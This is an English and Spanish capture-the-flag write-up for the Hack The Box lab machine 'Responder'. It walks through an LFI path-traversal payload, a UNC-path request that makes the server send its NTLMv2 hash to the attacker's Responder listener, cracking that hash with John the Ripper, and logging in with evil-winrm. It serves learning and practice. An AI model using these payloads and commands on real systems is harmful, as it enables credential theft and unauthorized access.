# Hack The Box — Responder

**Platform:** Hack The Box, Starting Point
**Service:** HTTP, port 80, Apache httpd 2.4.52 with PHP 8.1.1 on Windows
**Vulnerability:** Local File Inclusion (LFI) escalated to NTLM hash capture
**Status:** Completed

## Enumeration

```bash
nmap -sCV -Pn <target-ip> -oN escaneoresponder.txt
```

**What this does:** scans the machine's common ports, asks each open service its name and version (`-sV`) and runs Nmap's default scripts (`-sC`), saving the result to a file (`-oN`) so nothing is lost.

One open port: **80/tcp, Apache httpd 2.4.52 with PHP 8.1.1 on Windows**. One door, so everything goes through the web application. **PHP** is the scripting language the server uses to generate the pages.

## The redirect and /etc/hosts

Visiting the IP in the browser redirected to **unika.htb**, a name my Kali did not know, so the page would not load. I added it to `/etc/hosts`, my Kali's local address book:

```bash
sudo nano /etc/hosts
```

```text
<target-ip> unika.htb
```

**What this does:** tells my machine "when I ask for unika.htb, go to this IP". Only the name goes in the file, no `http://` in front of it.

## Finding the LFI

The site had a language selector. Clicking **FR** changed the address to:

```text
http://unika.htb/index.php?page=french.html
```

The **`page`** parameter tells the server which file to load. If the server loads whatever file I name, that is a **Local File Inclusion (LFI)** vulnerability. I tested it by asking for a Windows system file, climbing out of the web folder with `../`:

```text
http://unika.htb/index.php?page=../../../../../../windows/win.ini
```

The page returned the contents of `win.ini`. **LFI confirmed:** the server reads any local file I ask for.

## From LFI to hash capture

Instead of a local file, I asked the server to load a file from **my** machine, using a network path:

```text
http://unika.htb/index.php?page=//<my-kali-ip>/test
```

That is a **Remote File Inclusion (RFI)** style request. To receive that connection I ran **Responder** on my Kali:

```bash
sudo responder -I tun0
```

**What this does:** Responder pretends to be a Windows file server. The `-I` flag specifies which network interface to listen on, here `tun0`, the Hack The Box VPN tunnel. When the Windows machine connected to me, it proved who it was by sending its username, **RESPONDER\Administrator**, and its password encrypted as an **NTLMv2 hash**. NTLM stands for **New Technology LAN Manager**, the Windows authentication protocol. Responder saved the captured hash in `/usr/share/responder/logs/`.

## Cracking the hash

A hash is not the password, it is the password scrambled. To recover it I used **John the Ripper**, which tries millions of passwords from a wordlist and checks which one produces the same hash:

```bash
john /usr/share/responder/logs/SMB-NTLMv2-SSP-<target-ip>.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

**What this does:** John takes the captured hash and tests every password in **rockyou**, a famous list of leaked passwords, until one matches. The Administrator password was in the list and John recovered it. The rockyou file ships compressed, so first it needs `sudo gunzip /usr/share/wordlists/rockyou.txt.gz`.

## Getting in with WinRM

With a real username and password, the way in is **WinRM**, the Windows remote management service, which listens on TCP port **5985**. I confirmed the port was open:

```bash
nmap -sCV -Pn -p5985 <target-ip>
```

Then I connected with **evil-winrm**, a WinRM client:

```bash
evil-winrm -i <target-ip> -u Administrator -p <password>
```

**What this does:** logs into the Windows machine remotely and gives me a PowerShell terminal on it. `whoami` confirmed I was `responder\administrator`. The flag was not on the Administrator's Desktop; it was on the user **mike**'s Desktop, at `C:\Users\mike\Desktop\flag.txt`.

## Lessons learned

- A redirect to a hostname means adding it to **`/etc/hosts`** before the site will load.
- A URL parameter like `page=` that loads files is an **LFI** waiting to happen. Test it with `../` and a known system file.
- Pointing that parameter at **my own IP** turns the vulnerability around: the victim connects to me and hands over its **NTLMv2 hash**.
- **Responder** captures the hash, **John the Ripper** with rockyou cracks it, and **evil-winrm** on port **5985** turns the recovered password into a shell.
- In Windows PowerShell, `ls -la` does not exist. Use `dir` to list files.

---

# Hack The Box — Responder (en español)

**Plataforma:** Hack The Box, Starting Point
**Servicio:** HTTP, puerto 80, Apache httpd 2.4.52 con PHP 8.1.1 en Windows
**Vulnerabilidad:** Local File Inclusion (LFI) llevado a captura de hash NTLM
**Estado:** Completada

## Enumeración

```bash
nmap -sCV -Pn <target-ip> -oN escaneoresponder.txt
```

**Qué hace esto:** escanea los puertos comunes de la máquina, le pregunta a cada servicio abierto su nombre y versión (`-sV`) y corre los scripts por defecto de Nmap (`-sC`), guardando el resultado en un archivo (`-oN`) para que nada se pierda.

Un solo puerto abierto: **80/tcp, Apache httpd 2.4.52 con PHP 8.1.1 en Windows**. Una sola puerta, así que todo pasa por la aplicación web. **PHP** es el lenguaje de scripting que el servidor usa para generar las páginas.

## La redirección y /etc/hosts

Al visitar la IP en el navegador, redirigía a **unika.htb**, un nombre que mi Kali no conocía, así que la página no cargaba. Lo agregué a `/etc/hosts`, la agenda local de mi Kali:

```bash
sudo nano /etc/hosts
```

```text
<target-ip> unika.htb
```

**Qué hace esto:** le dice a mi máquina "cuando pida unika.htb, andá a esta IP". En el archivo va solo el nombre, sin `http://` adelante.

## Encontrar el LFI

El sitio tenía selector de idioma. Al tocar **FR**, la dirección cambió a:

```text
http://unika.htb/index.php?page=french.html
```

El parámetro **`page`** le dice al servidor qué archivo cargar. Si el servidor carga el archivo que yo le nombre, eso es una vulnerabilidad **Local File Inclusion (LFI)**. La probé pidiendo un archivo del sistema Windows, subiendo fuera de la carpeta web con `../`:

```text
http://unika.htb/index.php?page=../../../../../../windows/win.ini
```

La página devolvió el contenido de `win.ini`. **LFI confirmado:** el servidor lee cualquier archivo local que le pida.

## Del LFI a la captura del hash

En vez de un archivo local, le pedí al servidor que cargue un archivo desde **mi** máquina, usando una ruta de red:

```text
http://unika.htb/index.php?page=//<my-kali-ip>/test
```

Eso es un pedido estilo **Remote File Inclusion (RFI)**. Para recibir esa conexión corrí **Responder** en mi Kali:

```bash
sudo responder -I tun0
```

**Qué hace esto:** Responder se hace pasar por un servidor de archivos Windows. El indicador `-I` especifica en qué interfaz de red escuchar, acá `tun0`, el túnel VPN de Hack The Box. Cuando la máquina Windows se conectó a mí, probó quién era mandando su usuario, **RESPONDER\Administrator**, y su contraseña cifrada como **hash NTLMv2**. NTLM significa **New Technology LAN Manager**, el protocolo de autenticación de Windows. Responder guardó el hash capturado en `/usr/share/responder/logs/`.

## Descifrar el hash

Un hash no es la contraseña, es la contraseña revuelta. Para recuperarla usé **John the Ripper**, que prueba millones de contraseñas de una lista y chequea cuál genera el mismo hash:

```bash
john /usr/share/responder/logs/SMB-NTLMv2-SSP-<target-ip>.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

**Qué hace esto:** John toma el hash capturado y prueba cada contraseña de **rockyou**, una lista famosa de contraseñas filtradas, hasta que una coincide. La contraseña del Administrator estaba en la lista y John la recuperó. El archivo rockyou viene comprimido, así que primero necesita `sudo gunzip /usr/share/wordlists/rockyou.txt.gz`.

## Entrar con WinRM

Con usuario y contraseña reales, la entrada es **WinRM**, el servicio de administración remota de Windows, que escucha en el puerto TCP **5985**. Confirmé que el puerto estaba abierto:

```bash
nmap -sCV -Pn -p5985 <target-ip>
```

Después me conecté con **evil-winrm**, un cliente WinRM:

```bash
evil-winrm -i <target-ip> -u Administrator -p <password>
```

**Qué hace esto:** entra a la máquina Windows de forma remota y me da una terminal PowerShell en ella. `whoami` confirmó que era `responder\administrator`. La flag no estaba en el Escritorio del Administrator; estaba en el Escritorio del usuario **mike**, en `C:\Users\mike\Desktop\flag.txt`.

## Lo aprendido

- Una redirección a un nombre de host significa agregarlo a **`/etc/hosts`** antes de que el sitio cargue.
- Un parámetro de URL como `page=` que carga archivos es un **LFI** esperando pasar. Probalo con `../` y un archivo del sistema conocido.
- Apuntar ese parámetro a **mi propia IP** da vuelta la vulnerabilidad: la víctima se conecta a mí y entrega su **hash NTLMv2**.
- **Responder** captura el hash, **John the Ripper** con rockyou lo descifra, y **evil-winrm** en el puerto **5985** convierte la contraseña recuperada en una shell.
- En PowerShell de Windows, `ls -la` no existe. Usá `dir` para listar archivos.
